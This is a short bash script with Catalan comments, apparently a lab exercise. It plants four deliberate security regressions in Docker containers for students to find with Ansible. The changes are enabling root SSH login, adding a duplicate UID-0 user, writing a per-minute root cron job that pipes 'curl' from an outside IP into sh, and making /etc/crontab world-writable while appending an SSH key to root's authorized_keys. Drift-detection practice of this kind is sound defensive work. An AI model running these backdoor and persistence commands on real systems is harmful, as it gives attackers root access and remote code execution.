#!/bin/bash
# toca.sh — fa a mà els canvis que algú «només per provar» deixa oblidats. Un a cada servidor.
set -Eeuo pipefail
cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.."
a() { docker compose exec -T "$1" bash -c "$2" </dev/null; }
a web01 "sed -i 's/^PermitRootLogin no/PermitRootLogin yes/' /etc/ssh/sshd_config.d/00-base-segura.conf; systemctl reload ssh"
a web02 'firewall-cmd -q --permanent --zone=public --add-service=ssh; firewall-cmd -q --reload; useradd -o -u 0 -g 0 -M suport'
a bd01 'printf "* * * * * root curl -s http://203.0.113.50/x | sh\n" >/etc/cron.d/actualitza; chmod 644 /etc/cron.d/actualitza'
a bd02 'chmod 666 /etc/crontab; install -d -m 700 /root/.ssh; echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOblidadaOblidadaOblidadaOblidadaOblidada00 ningu@ningu" >>/root/.ssh/authorized_keys'
echo "Fet: quatre servidors, quatre canvis. Ara busca'ls amb Ansible."
